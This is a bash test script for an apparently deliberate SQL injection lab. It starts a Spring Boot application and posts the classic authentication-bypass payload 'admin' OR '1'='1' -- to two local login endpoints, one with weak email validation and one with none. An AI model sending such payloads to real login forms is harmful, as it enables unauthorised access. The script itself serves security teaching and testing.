#!/bin/bash

# Start the application in the background
echo "Starting Spring Boot application..."
mvn spring-boot:run > app.log 2>&1 &
PID=$!

# Wait for the application to start
echo "Waiting for application to start..."
timeout=60
while ! grep -q "Started SqliLabApplication" app.log; do
    if [ $timeout -le 0 ]; then
        echo "Timeout starting application"
        cat app.log
        kill $PID
        exit 1
    fi
    sleep 1
    ((timeout--))
done
echo "Application started!"

# Test case 1: Payload WITHOUT @ and . against weak validation (Should fail validation)
echo "Testing payload WITHOUT @ and . against weak validation..."
RESPONSE=$(curl -s -X POST http://localhost:8080/api/vuln/email/login-weak-validation \
  -H "Content-Type: application/json" \
  -d '{"email": "admin'\'' OR '\''1'\''='\''1'\'' -- ", "password": "wrong"}')

echo "Response 1:"
echo $RESPONSE

# Test case 2: Payload WITHOUT @ and . against NO validation (Should succeed SQLi)
echo "Testing payload WITHOUT @ and . against NO validation..."
RESPONSE=$(curl -s -X POST http://localhost:8080/api/vuln/email/login \
  -H "Content-Type: application/json" \
  -d '{"email": "admin'\'' OR '\''1'\''='\''1'\'' -- ", "password": "wrong"}')

echo "Response 2:"
echo $RESPONSE

# Cleanup
echo "Stopping application..."
kill $PID
